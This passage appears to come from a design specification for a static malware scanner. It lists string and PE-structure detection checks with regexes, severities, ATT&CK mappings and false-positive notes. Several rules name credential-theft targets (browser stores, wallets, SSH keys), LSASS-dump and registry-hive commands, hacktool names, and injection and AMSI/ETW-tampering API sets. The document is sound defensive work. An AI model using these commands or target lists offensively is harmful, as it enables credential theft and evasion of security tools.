- **Logic:** Browser: `\\User Data\\Default\\(?:Login Data|Cookies|Web Data)`, `Local State`, `logins\.json`, `key[34]\.db`, `cookies\.sqlite`. Wallet: `wallet\.dat`, `\\Exodus\\`, `\\Electrum\\wallets`, `\\Atomic\\Local Storage`, `nkbihfbeogaeaoehlefnkodbefgpgknn` (MetaMask ID), `\\Ethereum\\keystore`. Messaging: `\\Telegram Desktop\\tdata`, `\\discord\\Local Storage\\leveldb`. Clients: `FileZilla\\recentservers\.xml`, `\\Thunderbird\\Profiles`, `\\.ssh\\id_rsa`. macOS: `Library/Keychains`, `security\s+find-generic-password`.
- **Rationale:** A stealer profile. A single target (e.g. only `Cookies`) is also seen in legitimate software; several groups together are a strong indicator.
- **FP:** Medium (browser backup and migration tools, password managers).

#### STR-020 — Ransom note indicators
`Type:` * · `Sev.:` high · `Cat.:` capability (`11.3/capability/ransomware_logic`, `dedup_key: ransomware`) · `ATT&CK:` T1486 · `Lib:` stdlib · `Priority:` MVP · `CL:` 6.9 CP-6
- **Logic:** At least two indicator classes within the same 4 KB: (a) phrases `(?:your|all)\s+(?:files|data|documents)\s+(?:have\s+been|are|were)\s+encrypted`, `decrypt(?:ion)?\s+(?:tool|key|software)`, `do\s+not\s+(?:rename|modify)\s+(?:encrypted\s+)?files`; (b) payment `\bbitcoin\b|\bBTC\b|\bmonero\b|\bXMR\b`, BTC address `\b(?:bc1|[13])[a-zA-HJ-NP-Z0-9]{25,59}\b`; (c) contact `.onion`, `tox\s*id`, `@(?:onionmail|proton|tutanota)`; (d) note file name `(?:README|HOW_TO|RESTORE|DECRYPT)[_-]?[A-Z_]*\.(?:txt|html?|hta)`.
- **Rationale:** A binary or script containing ransom note text has almost no legitimate explanation.
- **FP:** Low (security reports and training documents; since these are `pdf`/`ooxml`, the context is added to the description).

#### STR-021 — PDB path and suspicious project name
`Type:` pe_group, elf · `Sev.:` info → medium: the PDB path contains a suspicious keyword · `Cat.:` meta · `ATT&CK:` — · `Lib:` stdlib / pefile · `Priority:` MVP · `CL:` 3.5, 4.1
- **Logic:** For PE, the CodeView `RSDS` record is read from the debug directory (pefile); for other types the regex `[A-Za-z]:\\[^\x00]{3,240}\.pdb` is used. Suspicious words: `\b(?:rat|stealer|grabber|loader|dropper|crypter|inject(?:or)?|payload|shellcode|keylog|ransom|bypass|uac|exploit|backdoor|bot|stub|fud|rootkit)\b`. The user name is masked in the evidence (`C:\Users\<user>\…`).
- **Rationale:** The PDB is a clustering pivot (info). An explicitly malicious term in the project name reflects developer intent (medium). It may be fake (CL 6.11), which is why it is not high.
- **FP:** Low (security research tools; the word "bot" in chatbots). A word boundary is mandatory.

#### STR-022 — Remote management (RMM) tool configuration trace
`Type:` * · `Sev.:` low · `Cat.:` capability · `ATT&CK:` T1219 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.13
- **Logic:** `ScreenConnect\.Client`, `\.screenconnect\.com`, `relay\.screenconnect`, `h=[\w.-]+&p=\d+&k=` (ScreenConnect parameters), `client32\.ini` + `GatewayAddress=`, `NetSupport`, `AnyDesk` + `ad\.anynet`, `atera`, `SimpleHelp`, `remoteutilities`, `MeshAgent`, `tacticalrmm`.
- **Rationale:** RMM tools are legitimate software. Coming with an actor configuration makes them Malicious (CL 11.2), but whether the configuration belongs to an actor cannot be known statically. That is why it is low and passed to the AI as context.
- **FP:** High (internal RMM use).

#### STR-023 — Domain / AD discovery commands
`Type:` * · `Sev.:` medium · `Cat.:` capability · `ATT&CK:` T1087.002, T1482, T1069.002 · `Lib:` stdlib · `Priority:` MVP · `CL:` 6.9 CP-5
- **Logic:** `nltest(?:\.exe)?\s+/(?:domain_trusts|dclist)`, `net(?:1)?\s+group\s+"?domain\s+admins`, `net(?:1)?\s+user\s+/domain`, `dsquery\s`, `AdFind(?:\.exe)?`, `Get-ADComputer`, `SharpHound`, `Invoke-BloodHound`, `setspn\s+-[qT]`.
- **Rationale:** Post-initial-access discovery steps; common in loaders and hands-on-keyboard scripts.
- **FP:** Medium (administration scripts).

#### STR-024 — LSASS dump / credential theft tool traces
`Type:` * (SCR-015 suppresses for script_group) · `Sev.:` high · `Cat.:` capability (`11.3/capability/credential_theft`, `dedup_key: credential_theft`) · `ATT&CK:` T1003.001, T1003.002 · `Lib:` stdlib · `Priority:` MVP · `CL:` 6.9 CP-5
- **Logic:** `comsvcs(?:\.dll)?[,\s]+(?:#24|MiniDump)`, `procdump(?:64)?(?:\.exe)?\s+.*-ma\s+.*lsass`, `sekurlsa::`, `lsadump::`, `kerberos::golden`, `reg(?:\.exe)?\s+save\s+hklm\\(?:sam|security|system)`, `ntdsutil.*"ifm"`, `\\lsass\.exe` + `MiniDumpWriteDump` (on the same artifact).
- **Rationale:** Direct credential theft capability; not seen in legitimate end-user software.
- **FP:** Low (security/forensic tools).

#### STR-025 — Default artefacts of attack frameworks
`Type:` * · `Sev.:` high · `Cat.:` capability (`11.3/capability/injection_shellcode`, `dedup_key: c2_framework`) · `ATT&CK:` T1071.001, T1055 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.27, 6.7
- **Logic:** Cobalt Strike default named pipes `\\\\\.\\pipe\\(?:MSSE-\d+-server|msagent_[0-9a-f]{2}|status_[0-9a-f]{2}|postex_[0-9a-f]{4}|postex_ssh_[0-9a-f]{4})`, `%c%c%c%c%c%c%c%c%cMSSE-%d-server`; `ReflectiveLoader` + `beacon` strings on the same artifact; Sliver `sliverpb`, `github\.com/bishopfox/sliver`; Metasploit `meterpreter`, `metsrv\.dll`, `ext_server_`; Havoc `demon\.x64`; Mythic `mythic`, `apfell`; Donut `donut` + `instance`. The constant list is in `patterns/c2_frameworks.yaml`.
- **Rationale:** The default artefacts of known attack frameworks are not found in legitimate software (except in a red team context).
- **FP:** Low (authorised red team engagements; this context is interpreted separately).

#### STR-026 — Known attack/hacktool names
`Type:` * · `Sev.:` medium → high: ≥ 2 different tools or a tool pair (`mimikatz` + `sekurlsa`) · `Cat.:` capability · `ATT&CK:` T1588.002 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.13, 6.9
- **Logic:** `\b(?:mimikatz|rubeus|seatbelt|sharphound|bloodhound|lazagne|kekeo|safetykatz|nanodump|pypykatz|impacket|crackmapexec|netexec|responder|chisel|ligolo|rclone\s+(?:copy|sync)|mega(?:cmd|-?put))\b`. Classes: credential, discovery, tunneling, exfil. `rclone`/`mega` count only in command form.
- **Rationale:** Post-exploitation and exfil tools. A hacktool can also fall into the PUA class (CL 11.1).
- **FP:** Medium (security teams' files, documentation/training content).

#### STR-027 — Host IOCs (file hash / registry key / file path / mutex)
`Type:` * · `Sev.:` info · `Cat.:` meta · `ATT&CK:` — · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.5, 7.1
- **Logic:** MD5/SHA-1/SHA-256 `(?<![0-9a-z])(?:[0-9a-f]{64}|[0-9a-f]{40}|[0-9a-f]{32})(?![0-9a-z])` written in one case with a digest-like character mix (lookup tables, `0000…` runs, hex-encoded small integers and format-internal identifiers such as PDF `/ID`, `/DocChecksum`, XMP `uuid:` rejected); registry keys under `HKLM`/`HKCU`/`HKCR`/`HKU`/`HKCC` (and long forms); Windows paths (drive, `%VAR%`, `$env:VAR`, `\\?\`) that end in a file name with an extension or sit in a user-writable location (AppData, Temp, ProgramData, Users\Public, Startup, Windows\Temp, Windows\Tasks), Windows system and Program Files paths dropped, user names masked; Unix/macOS paths under `/tmp`, `/var/tmp`, `/dev/shm`, `/etc`, `/usr/local`, `/opt`, `~`, `/Library`, `/Users`, `/home`, `/root`; named objects `Global\…`, `Local\…`, `Session\N\…` (mutex). Kinds are interleaved within the evidence cap; `pattern_id` `ioc.hash` / `ioc.registry` / `ioc.path` / `ioc.mutex` feeds the IOC list.
- **Rationale:** Pivots for threat intelligence, endpoint hunting and detection rules (CL 7.1). Not a risk on its own.
- **FP:** Not applicable (info); paths and hashes in documentation text are reported as well.

---
### 8.3 PE — Windows Portable Executable

> `Type:` `pe_group` (`pe_exe`, `pe_dll`, `pe_driver`, `dotnet`) unless stated otherwise. All PE checks use the shared `pefile.PE(data=…, fast_load=False)` object; if parsing fails they become `skipped:parse_failed` (GEN-012 produces a finding). In import checks, import names are lowercased and the `A`/`W`/`Ex`/`ExA`/`ExW` suffixes are normalised. Delay-load imports (`DIRECTORY_ENTRY_DELAY_IMPORT`) are merged with normal imports.
>
> **Import sets** are taken from CL Appendix 14.2 and kept in `patterns/pe_api_sets.yaml`. Each set is a separate check (K2: different ATT&CK technique). In .NET assemblies the native imports are almost only `mscoree.dll!_CorExeMain`, so for PE-008..PE-017 the `dotnet` type returns `passed`; P/Invoke use in .NET is evaluated in NET-004.

#### PE-001 — Known packer / protector section name
`Type:` pe_group · `Sev.:` medium (low for UPX) · `Cat.:` structure (`11.3/structure/packer`, for UPX `11.3/structure/packer_upx`; `dedup_key: packer`) · `ATT&CK:` T1027.002 · `Lib:` pefile · `Priority:` MVP · `CL:` 4.1, 6.1
- **Logic:** Section names (nulls trimmed) are compared with this list: `UPX0 UPX1 UPX2 UPX! .UPX .themida .winlice .vmp0 .vmp1 .vmp2 .enigma1 .enigma2 .aspack .adata .MPRESS1 .MPRESS2 .petite .packed .nsp0 .nsp1 .perplex .yP .y0da .boom .ccg .kkrunchy .Upack .ByDwing pebundle PEPACK!! .taz .mew .MaskPE .rlpack .spack .svkp .shrink1 .shrink2 .pec1 .pec2 PELOCKnt .neolite .neolit .ConfuserEx`. The `UPX!` signature (the first 1 KB of the file or section data) is also searched for. Evidence: section name and packer name.
- **Rationale:** A packer hides code and reduces static visibility. Medium because it is also used in legitimate software; low for UPX because it is very common and easy to unpack (CL 11.3: UPX +5).
- **FP:** Medium (legitimately packed software, game protection, licensing).

#### PE-002 — Non-standard or random section name
`Type:` pe_group · `Sev.:` low · `Cat.:` structure (`11.3/structure/section_anomaly`, `dedup_key: section_anomaly`) · `ATT&CK:` T1027.002 · `Lib:` pefile · `Priority:` MVP · `CL:` 4.1
- **Logic:** A section name becomes evidence if it is one of these: empty (`\x00` × 8), contains unprintable characters, is not in the list of known compiler/linker names (`.text .rdata .data .bss .rsrc .reloc .pdata .tls .idata .edata .CRT .gfids .00cfg .didat .xdata .debug .orpc .sxdata .textbss .itext .didata .ndata .rodata .eh_fram .gnu_deb .symtab /4 /14 /19 /29 /41 /55 /67 /80 /91 .ptext .wixburn CODE DATA BSS .stab .stabstr _RDATA .retplne .voltbl .fptable .msvcjmc .cfguard`) and is not in the PE-001 list. ≥ 1 piece of evidence is enough for a hit.
- **Rationale:** Random names can indicate custom crypters or hand-modified packers (CL 4.1: "modified UPX").
- **FP:** Medium (lesser-known compilers, game engines, special sections of Go/Rust toolchains).

#### PE-003 — High-entropy section
`Type:` pe_group · `Sev.:` low → medium: the high-entropy section is executable (`IMAGE_SCN_MEM_EXECUTE`) or `.text` · `Cat.:` structure (`dedup_key: packer`) · `ATT&CK:` T1027.002 · `Lib:` pefile · `Priority:` MVP · `CL:` 3.4, 4.1
- **Logic:** `section.get_entropy()` for every section with ≥ 1 KB of raw data. Threshold ≥ 7.2. `.rsrc` is not evaluated in this check (left to PE-024). Evidence: section name, entropy, size.
- **Rationale:** High entropy in an executable code section points to encrypted/compressed code.
- **FP:** Medium (legitimate packers, compressed data sections).

#### PE-004 — Empty raw data, large virtual size
`Type:` pe_group · `Sev.:` medium · `Cat.:` structure (`11.3/structure/section_anomaly`, `dedup_key: section_anomaly`) · `ATT&CK:` T1027.002 · `Lib:` pefile · `Priority:` MVP · `CL:` 4.1, 6.1
- **Logic:** An executable or writable section with `SizeOfRawData == 0` and `Misc_VirtualSize ≥ 64 KB`; or `Misc_VirtualSize / max(SizeOfRawData,1) ≥ 10` and `Misc_VirtualSize ≥ 256 KB`. `.bss`, `.tls` and non-executable sections named `.data` are excluded.
- **Rationale:** Shows that space is reserved for code to be unpacked in memory (the UPX0 pattern).
- **FP:** Low-medium.

#### PE-005 — RWX section
`Type:` pe_group · `Sev.:` medium → high: the RWX section also contains the entry point · `Cat.:` structure (`11.3/structure/section_anomaly`, `dedup_key: section_anomaly`) · `ATT&CK:` T1027.002 · `Lib:` pefile · `Priority:` MVP · `CL:` 4.1 · `Slug:` `PE.SECTION.RWX`
- **Logic:** `Characteristics & (IMAGE_SCN_MEM_READ|IMAGE_SCN_MEM_WRITE|IMAGE_SCN_MEM_EXECUTE) == all`. Evidence: section name, characteristics hex value, entropy.
- **Rationale:** Writable and executable memory is needed for self-modifying code and unpacking stubs. Modern compilers do not produce it.
- **FP:** Medium (old Delphi/VB/Watcom binaries, some packers).

#### PE-006 — Entry point in an abnormal location
`Type:` pe_group (excluding resource-only DLLs) · `Sev.:` medium · `Cat.:` structure (`11.3/structure/section_anomaly`, `dedup_key: section_anomaly`) · `ATT&CK:` T1027.002 · `Lib:` pefile · `Priority:` MVP · `CL:` 4.1
- **Logic:** Which section does `AddressOfEntryPoint` fall into? Hit in these cases: (a) in the last section and that section is not `.text`/`CODE`/`.itext`; (b) in no section (inside the header or overlay); (c) in a non-executable section; (d) `pe_exe` and `EP == 0`. For `pe_dll`, `EP == 0` is normal; if there are no exports or code (a resource-only DLL) it does not apply at all.
- **Rationale:** An indicator of packers and file infectors (CL 4.1).
- **FP:** Low-medium (some installers; in .NET the EP is never outside `.text`).

#### PE-007 — Minimal import table (dynamic resolution)
`Type:` pe_exe, pe_dll (excluding dotnet) · `Sev.:` medium · `Cat.:` structure (`11.3/structure/minimal_imports`) · `ATT&CK:` T1027.007, T1106 · `Lib:` pefile · `Priority:` MVP · `CL:` 4.1, 6.1
- **Logic:** Total number of imported functions ≤ 10 **and** the imports contain at least two of this set: `loadlibrary`, `getprocaddress`, `virtualalloc`, `virtualprotect`, `getmodulehandle`, `ldrloaddll`, `ldrgetprocedureaddress`. Or the import table is completely empty and the file is ≥ 10 KB. Statically linked Go binaries (the `.go.buildinfo` or `Go build ID:` string) are excluded.
- **Rationale:** Shows that APIs are resolved at run time: a packer or API hashing (CL 3.6 last item).
- **FP:** Medium (small utility tools, some compilers).

#### PE-008 — Ordinal-only imports
`Type:` pe_exe, pe_dll · `Sev.:` low · `Cat.:` structure · `ATT&CK:` T1027 · `Lib:` pefile · `Priority:` MVP · `CL:` 4.1
- **Logic:** The ratio of functions imported by ordinal is ≥ 50% and their number ≥ 5; ordinals of `ws2_32.dll`, `oleaut32.dll`, `wsock32.dll`, `mfc*.dll` and `comctl32.dll` are excluded (legitimate and common).
- **Rationale:** May be an attempt to hide API names.
- **FP:** Medium.

#### PE-009 — Shellcode loader API set
`Type:` pe_exe, pe_dll · `Sev.:` medium → high: a callback-abuse API is also present · `Cat.:` capability (`11.3/capability/injection_shellcode`, `dedup_key: injection`) · `ATT&CK:` T1620, T1106 · `Lib:` pefile · `Priority:` MVP · `CL:` 4.1, 14.2
- **Logic:** Memory allocation (`virtualalloc`, `ntallocatevirtualmemory`, `heapcreate`) **and** protection change or copy (`virtualprotect`, `ntprotectvirtualmemory`, `rtlmovememory`, `rtlcopymemory`) **and** execution (`createthread`, `ntcreatethreadex`, `rtlcreateuserthread`) imports present together. Callback abuse APIs for escalation: `enumsystemlocalesa`, `enumwindows`, `enumchildwindows`, `createthreadpoolwait`, `certenumsystemstore`, `enumdisplaymonitors`, `enumfontfamiliesex`, `createtimerqueuetimer`.
- **Rationale:** The classic pattern of in-memory payload execution capability (CL 4.1 "Shellcode loader patterns").
- **FP:** Medium (JIT engines, games, browsers). Evaluated with context in signed, widespread software.

#### PE-010 — Process injection API set
`Type:` pe_exe, pe_dll · `Sev.:` high · `Cat.:` capability (`11.3/capability/injection_shellcode`, `dedup_key: injection`) · `ATT&CK:` T1055 · `Lib:` pefile · `Priority:` MVP · `CL:` 6.9 CP-1, 14.2
- **Logic:** Hit if one of these patterns is fully met: (a) classic: `openprocess` + (`virtualallocex` or `ntallocatevirtualmemory`) + (`writeprocessmemory` or `ntwritevirtualmemory`) + (`createremotethread` or `ntcreatethreadex` or `rtlcreateuserthread`); (b) APC: `openthread`/`createprocess` + `queueuserapc`/`ntqueueapcthread` + `writeprocessmemory`; (c) hollowing: `createprocess` + (`ntunmapviewofsection` or `zwunmapviewofsection`) + `setthreadcontext` + `resumethread`; (d) section mapping: `ntcreatesection` + `ntmapviewofsection`. Evidence: the matching pattern name and APIs.
- **Rationale:** The capability to write code into another process's memory and run it. Rare in legitimate end-user software (PRD FR-27 example).
- **FP:** Low-medium (debuggers, security products, anti-cheat).
- **Suppresses:** PE-009 (same API evidence).

#### PE-011 — Anti-debug APIs
`Type:` pe_exe, pe_dll · `Sev.:` low → medium: ≥ 3 different APIs · `Cat.:` capability (`11.3/capability/anti_analysis`, `dedup_key: anti_analysis`) · `ATT&CK:` T1622 · `Lib:` pefile · `Priority:` MVP · `CL:` 6.5 AA-1
- **Logic:** `isdebuggerpresent`, `checkremotedebuggerpresent`, `ntqueryinformationprocess`, `zwqueryinformationprocess`, `ntsetinformationthread`, `outputdebugstring`, `debugactiveprocess`, `ntclose` + `closehandle` (not counted on its own), `getthreadcontext` (for Dr registers; not counted on its own). Counted APIs: the first six.
- **Rationale:** A single API (especially `IsDebuggerPresent`) is also imported by the CRT. Several different checks point to deliberate anti-debugging.
- **FP:** High for a single API (MSVC CRT), medium for multiple APIs.

#### PE-012 — Keylogging and screen capture APIs
`Type:` pe_exe, pe_dll · `Sev.:` medium → high: `setwindowshookex` together with `getasynckeystate`/`getkeystate`, or a keyboard hook + a network API · `Cat.:` capability (`11.3/capability/credential_theft`, `dedup_key: collection`) · `ATT&CK:` T1056.001, T1113 · `Lib:` pefile · `Priority:` MVP · `CL:` 6.9 CP-5, 14.2
- **Logic:** Keyboard: `setwindowshookex`, `getasynckeystate`, `getkeystate`, `getkeyboardstate`, `registerrawinputdevices` + `getrawinputdata`. Screen: `bitblt` + `getdc`/`getwindowdc` + `createcompatiblebitmap`. Clipboard: `getclipboarddata` + `openclipboard`. A hit requires the full pattern of at least one category. Network API = any from the PE-016 set.
- **Rationale:** The capability to collect user input and the screen.
- **FP:** Medium (screen recorders, remote desktop, accessibility and gaming software).

#### PE-013 — Credential access APIs
`Type:` pe_exe, pe_dll · `Sev.:` medium → high: `minidumpwritedump` together with the `lsass` string in the same file · `Cat.:` capability (`11.3/capability/credential_theft`, `dedup_key: credential_theft`) · `ATT&CK:` T1555, T1003.001 · `Lib:` pefile · `Priority:` MVP · `CL:` 6.9 CP-5
- **Logic:** `cryptunprotectdata` + (STR-019 browser path strings on the same artifact — this is not an escalation; the presence of the strings is looked at as **a feature of the same artifact**); `credenumerate`, `credread`, `lsaretrieveprivatedata`, `samiconnect`, `minidumpwritedump`. Hit: at least one of the listed APIs and at least one of the `lsass`/`Login Data`/`logins.json`/`wallet` strings in the text view.
- **Rationale:** Access to stored credentials.
- **FP:** Medium (password managers, browsers, crash dump tools).

#### PE-014 — Process / system discovery and environment check APIs
`Type:` pe_exe, pe_dll · `Sev.:` low · `Cat.:` capability (`dedup_key: anti_analysis`) · `ATT&CK:` T1057, T1082, T1497.001 · `Lib:` pefile · `Priority:` MVP · `CL:` 14.2
- **Logic:** `createtoolhelp32snapshot` + `process32first` + `process32next`; and at least two of the `getsysteminfo`/`globalmemorystatusex`/`getdiskfreespaceex`/`getsystemmetrics` groups.
- **Rationale:** Environment inspection (RAM/CPU/disk for sandbox detection) and process listing. Low because it is very common.
- **FP:** High.

#### PE-015 — Persistence and service APIs
`Type:` pe_exe, pe_dll · `Sev.:` low → medium: a Run key or Startup path is also in the text view · `Cat.:` capability (`11.3/capability/persistence`, `dedup_key: persistence`) · `ATT&CK:` T1547.001, T1543.003 · `Lib:` pefile · `Priority:` MVP · `CL:` 6.9 CP-2, 14.2
- **Logic:** `regsetvalueex` + `regcreatekeyex`/`regopenkeyex`; `createservice`, `changeserviceconfig`, `changeserviceconfig2`; for the COM task scheduler `cocreateinstance` + the `ITaskService`/`{0F87369F-A4E5-4CFC-BD3E-73E6154572DD}` string.
- **Rationale:** Persistence capability. The base severity is low because it is very common in installers.
- **FP:** High (installers and service applications).

#### PE-016 — Download and network APIs
`Type:` pe_exe, pe_dll · `Sev.:` low → medium: `urldownloadtofile` or (`internetopenurl`/`winhttpopenrequest` + `shellexecute`/`createprocess`/`winexec`) · `Cat.:` capability (`11.3/capability/download_cradle`, `dedup_key: download_exec`) · `ATT&CK:` T1105, T1071.001 · `Lib:` pefile · `Priority:` MVP · `CL:` 14.2
- **Logic:** Network: `internetopen`, `internetopenurl`, `internetreadfile`, `httpsendrequest`, `winhttp*`, `urldownloadtofile`, `wsastartup` + `connect`/`send`/`recv`, `dnsquery_`. Execution: `shellexecute`, `createprocess`, `winexec`.
- **Rationale:** Network access is ordinary (low). The download + execute API pair is a downloader profile (PRD FR-27: `URLDownloadToFile → medium`).
- **FP:** High (low), medium (medium).

#### PE-017 — Defense evasion (AMSI / ETW / mitigation / PPID)
`Type:` pe_exe, pe_dll · `Sev.:` high · `Cat.:` capability (`11.3/capability/anti_analysis`, `dedup_key: defense_tamper`) · `ATT&CK:` T1562.001, T1134.004 · `Lib:` pefile · `Priority:` MVP · `CL:` 6.5 AA-9, 14.2
- **Logic:** `AmsiScanBuffer`, `AmsiOpenSession`, `amsi.dll` in the text view together with a `virtualprotect`/`writeprocessmemory` import; `EtwEventWrite`/`NtTraceEvent` + `virtualprotect`; `updateprocthreadattribute` + the `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` constant (`0x00020000`) or `initializeprocthreadattributelist`; `setprocessmitigationpolicy`; the `\KnownDlls\ntdll.dll` or `C:\Windows\System32\ntdll.dll` string + `ntmapviewofsection`/`mapviewoffile` (unhooking). A hit requires at least one full pattern.
- **Rationale:** The capability to impair EDR/AV visibility; very rare in legitimate applications.
- **FP:** Low (security products, profilers).

#### PE-018 — Driver: dangerous kernel APIs
`Type:` pe_driver · `Sev.:` medium → high: process termination/callback removal + physical memory APIs together · `Cat.:` capability (`dedup_key: kernel`) · `ATT&CK:` T1068, T1562.001, T1014 · `Lib:` pefile · `Priority:` MVP · `CL:` 4.1 driver, 14.2
- **Logic:** `mmmapiospace`, `mmmapiospaceex`, `zwterminateprocess`, `zwopenprocess`, `obregistercallbacks`, `psssetcreateprocessnotifyroutine(ex)`, `cmregistercallback`, `zwmapviewofsection` + `\Device\PhysicalMemory`, `readmsr`/`__readmsr` + `writemsr`. The `\Device\` and `\DosDevices\` strings are also added as evidence.
- **Rationale:** The typical API set of BYOVD/EDR killers and rootkit drivers. Legitimate hardware drivers also access physical memory, so the base is medium.
- **FP:** Medium (hardware/overclocking drivers; this is also BYOVD itself).

#### PE-019 — Suspicious export names
`Type:` pe_dll, pe_exe · `Sev.:` medium → high: `ReflectiveLoader` or `_ReflectiveLoader@4` · `Cat.:` capability (`11.3/capability/injection_shellcode`) · `ATT&CK:` T1620, T1218.011 · `Lib:` pefile · `Priority:` MVP · `CL:` 4.1, 6.7
- **Logic:** Export names: `ReflectiveLoader`, `?ReflectiveLoader@@`, `_ReflectiveLoader@`, `DllRegisterServer` + export count ≤ 3 + unsigned file, `ServiceMain` + `pe_dll` + unsigned, a single export with a random name (`^[A-Za-z]{12,}$` and vowel ratio < 20%) or `^(?:Start|Run|Main|Entry|Init|Exec|Go|Load)$`, all exports pointing to the same address (a fake export table).
- **Rationale:** An indicator of loading via rundll32/regsvr32 and reflective DLL loading.
- **FP:** Medium (COM servers export `DllRegisterServer`; hence the unsigned + few exports condition).

#### PE-020 — Side-loading proxy DLL pattern
`Type:` pe_dll · `Sev.:` medium · `Cat.:` capability · `ATT&CK:` T1574.001 · `Lib:` pefile · `Priority:` NEXT · `CL:` 4.1, 3.7
- **Logic:** ≥ 80% of the exports are forwarders (in the `DLL.Func` form) **or** the DLL's internal name / file name is in the list of common side-load targets (`version.dll`, `winmm.dll`, `dbghelp.dll`, `uxtheme.dll`, `cryptsp.dll`, `wtsapi32.dll`, `libcurl.dll`, `vcruntime140.dll` etc., a local list derived from HijackLibs) and the file is unsigned.
- **Rationale:** A fake DLL to be loaded by a legitimate signed EXE (CL 3.7 side-loading context).
- **FP:** Medium (legitimate wrapper DLLs).

#### PE-021 — TLS callback present
`Type:` pe_group (excluding dotnet) · `Sev.:` low · `Cat.:` structure · `ATT&CK:` T1622 · `Lib:` pefile · `Priority:` MVP · `CL:` 4.1, 6.2
- **Logic:** `DIRECTORY_ENTRY_TLS.struct.AddressOfCallBacks != 0` and ≥ 1 non-zero address in the callback array. Evidence: callback RVAs and the section they fall into. If a callback is outside the EP's section, a note is added to the description.
- **Rationale:** The ability to run code before the EP; anti-debug and unpacking can hide here. MinGW/Delphi/Rust also use TLS callbacks, which is why it is low (CL 4.1: "presence is not enough").
- **FP:** High.

#### PE-022 — Timestamp anomaly
`Type:` pe_group · `Sev.:` low · `Cat.:` structure (`11.3/structure/timestamp_versioninfo`, `dedup_key: metadata_anomaly`) · `ATT&CK:` — · `Lib:` pefile · `Priority:` MVP · `CL:` 4.1
- **Logic:** `FileHeader.TimeDateStamp`: (a) 0; (b) > 1 day ahead of the reference time pinned at the start of the run; (c) < 1995-01-01 and the value is not the Delphi constant `0x2A425E19`; (d) if there is **no** `REPRO` entry in the debug directory and the export/debug/resource directory timestamps differ from the FileHeader by > 1 year. If `REPRO` is present, (a) and (d) do not apply. There is no ATT&CK mapping (CL 4.1: not mapped to T1070.006).
- **Rationale:** Manipulation or a special toolchain. Valuable for clustering, weak for risk.
- **FP:** Medium (reproducible builds, some compilers).

#### PE-023 — Fake or inconsistent VersionInfo
`Type:` pe_group · `Sev.:` medium → high: `CompanyName` contains "Microsoft" and there is no Authenticode signature · `Cat.:` structure (`11.3/structure/timestamp_versioninfo`, `dedup_key: metadata_anomaly`) · `ATT&CK:` T1036.005 · `Lib:` pefile · `Priority:` MVP · `CL:` 4.1
- **Logic:** `FileInfo/StringTable` is read. Hit conditions: (a) `CompanyName` ∈ {Microsoft, Google, Adobe, Mozilla, Apple, Oracle, Intel, NVIDIA, Cisco, Zoom} (case-insensitive, word match) and `IMAGE_DIRECTORY_ENTRY_SECURITY` empty; (b) `OriginalFilename` / `InternalName` is a known system file name (`svchost.exe`, `explorer.exe`, `lsass.exe`, `rundll32.exe`, `notepad.exe`, `chrome.exe` …) and the file is unsigned; (c) the `OriginalFilename` extension contradicts the real type (`.dll` but `pe_exe`).
- **Rationale:** Imitating a legitimate publisher (masquerading). An unsigned "Microsoft Corporation" is explicitly listed in CL 11.3.
- **FP:** Low-medium (unsigned Microsoft redistributables are rare; catalog-signed system files are not seen outside the system).

#### PE-024 — Embedded PE, archive or encrypted blob in a resource
`Type:` pe_group · `Sev.:` medium → high: the resource content is a PE/ELF or an executable inside an archive · `Cat.:` structure (`11.3/structure/high_entropy_stub`, `dedup_key: embedded_pe`) · `ATT&CK:` T1027.009 · `Lib:` pefile · `Priority:` MVP · `CL:` 4.1
- **Logic:** All resource entries (type/name/language) are walked. For each entry: (a) first bytes `MZ` (+ PE validation), `PK\x03\x04`, `7z`, `Rar!`, OLE2, `\x7fELF`; (b) size ≥ 32 KB, entropy ≥ 7.5 and type `RT_RCDATA`, `RT_HTML` or a custom (non-numeric or > 24) type, and not a known image/audio magic. For (a) a child is extracted. Evidence: `RT_RCDATA/101/1033`, size, entropy, magic.
- **Rationale:** Droppers carry the payload in resources (CL 4.1 Resources).
- **FP:** Medium (installers, legitimate tools carrying a PE inside a PE). If there is a GEN-015 installer detection, the severity is not escalated.
- **Suppresses:** GEN-009 (same resource offset), GEN-011 (same region).

#### PE-025 — Imitation of a document or system icon
`Type:` pe_exe · `Sev.:` medium · `Cat.:` delivery (`11.3/delivery/double_ext_rtlo_icon`) · `ATT&CK:` T1036.008 · `Lib:` pefile · `Priority:` NEXT · `CL:` 4.1
- **Logic:** The SHA256 and an 8×8 greyscale aHash of the `RT_GROUP_ICON` / `RT_ICON` data are compared with a local reference set (Word, Excel, PDF, folder, text document icons; synthetically produced references without licensing issues). Hit if the Hamming distance is ≤ 5.
- **Rationale:** Making an executable look like a document (CL 11.3 "icon imitation").
- **FP:** Medium (document editors themselves; if signed, evaluated with context).

#### PE-026 — Overlay present and suspicious
`Type:` pe_group · `Sev.:` low → medium: overlay ≥ 64 KB and entropy ≥ 7.2 · → high: the overlay starts with `MZ`/`PK`/OLE and there is no installer signature · `Cat.:` structure (`11.3/structure/high_entropy_stub`, `dedup_key: embedded_pe`) · `ATT&CK:` T1027.009 · `Lib:` pefile · `Priority:` MVP · `CL:` 3.3, 4.1
- **Logic:** `pe.get_overlay_data_start_offset()`. The Authenticode certificate table (the `IMAGE_DIRECTORY_ENTRY_SECURITY` range) is removed from the overlay. Hit if the remaining overlay is ≥ 1 KB. Evidence: offset, size, entropy, first 16 bytes of magic. If a GEN-015 signature (NSIS, Inno, PyInstaller, SFX) is recognised in the overlay, the severity stays low and the installer name is written to the description. The overlay is extracted as a child.
- **Rationale:** A hidden config or additional payload can be stored here (CL 4.1 Overlay).
- **FP:** Medium (installers, self-extracting archives).
- **Suppresses:** GEN-008, GEN-009 (same offset range).

#### PE-027 — Data appended outside the signature
`Type:` pe_group · `Sev.:` medium · `Cat.:` signature · `ATT&CK:` T1027.009, T1553.002 · `Lib:` pefile · `Priority:` MVP · `CL:` 3.7
- **Logic:** If there is a security directory: `VirtualAddress + Size < file size` (data after the signature) or the difference between `WIN_CERTIFICATE.dwLength` and the directory `Size` is > 8 bytes (data embedded in padding). Evidence: difference size and offset.
- **Rationale:** Hiding data without breaking the signature (CVE-2013-3900 class, CL 3.7).
- **FP:** Low-medium (some installers append tracking data afterwards).

#### PE-028 — No Authenticode signature
